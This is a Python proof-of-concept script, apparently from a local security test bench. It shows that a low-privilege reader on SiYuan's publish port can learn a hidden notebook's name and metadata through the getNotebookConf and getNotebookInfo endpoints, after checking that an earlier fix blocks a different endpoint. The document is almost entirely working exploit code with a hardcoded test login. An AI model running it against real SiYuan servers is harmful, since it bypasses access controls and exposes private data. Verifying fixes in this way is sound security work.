#!/usr/bin/env python3
"""Reader on the SiYuan publish port learns the name (and size/doc count/timestamps) of a
notebook whose publish access is "not visible", via getNotebookConf / getNotebookInfo.
usage: python3 -I proof.py http://127.0.0.1:6808 [hidden-notebook-id]
The reader cannot create notebooks, so the hidden notebook comes from the bench setup
(setup_site.py); its leaked id is read from /tmp/hidden-notebook-id.txt unless given."""
import base64, json, sys, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:6808").rstrip("/")
AUTH = "Basic " + base64.b64encode(b"reader:Local-test-only-0001!").decode()

def post(path, body):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json", "Authorization": AUTH})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw = r.read(); status = r.status
    except urllib.error.HTTPError as e:
        raw = e.read(); status = e.code
    try:
        return status, json.loads(raw) if raw else None
    except ValueError:
        return status, None

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

try:
    hid = sys.argv[2] if len(sys.argv) > 2 else open("/tmp/hidden-notebook-id.txt").read().strip()
except OSError:
    fail("no hidden notebook id")
if not hid:
    fail("empty hidden notebook id")

# Control 1: the reader's notebook listing hides the notebook.
st, ls = post("/api/notebook/lsNotebooks", {})
if st != 200 or not ls or ls.get("code") != 0:
    fail("cannot sign in as reader / lsNotebooks failed: %s %s" % (st, ls))
visible = ls["data"]["notebooks"]
print("control lsNotebooks (reader):", [(n["id"], n["name"]) for n in visible])
if any(n["id"] == hid for n in visible):
    fail("hidden notebook is listed to the reader; setup does not match")
# Control 2: the advisory's endpoint is now admin-only (the fix).
st, _ = post("/api/notebook/getEncryptedNotebookStatus", {})
print("control getEncryptedNotebookStatus (reader): HTTP", st)
if st != 403:
    fail("fixed endpoint not blocked")

# Gap: per-notebook metadata endpoints have no publish-access check.
st, conf = post("/api/notebook/getNotebookConf", {"notebook": hid})
st2, info = post("/api/notebook/getNotebookInfo", {"notebook": hid})
print("getNotebookConf (reader):", st, json.dumps(conf)[:400])
print("getNotebookInfo (reader):", st2, json.dumps(info)[:400])
leaked = []
if conf and conf.get("code") == 0 and conf["data"].get("box") == hid and conf["data"].get("name"):
    leaked.append(("getNotebookConf", conf["data"]["name"]))
if info and info.get("code") == 0 and info["data"]["boxInfo"].get("id") == hid and info["data"]["boxInfo"].get("name"):
    leaked.append(("getNotebookInfo", info["data"]["boxInfo"]["name"]))
visible_names = {n["name"] for n in visible}
leaked = [(ep, name) for ep, name in leaked if name not in visible_names]
if not leaked:
    fail("hidden notebook name not disclosed")
for ep, name in leaked:
    print("LEAK via %s: hidden notebook %s is named %r" % (ep, hid, name))
print("PROOF: OK")
sys.exit(0)
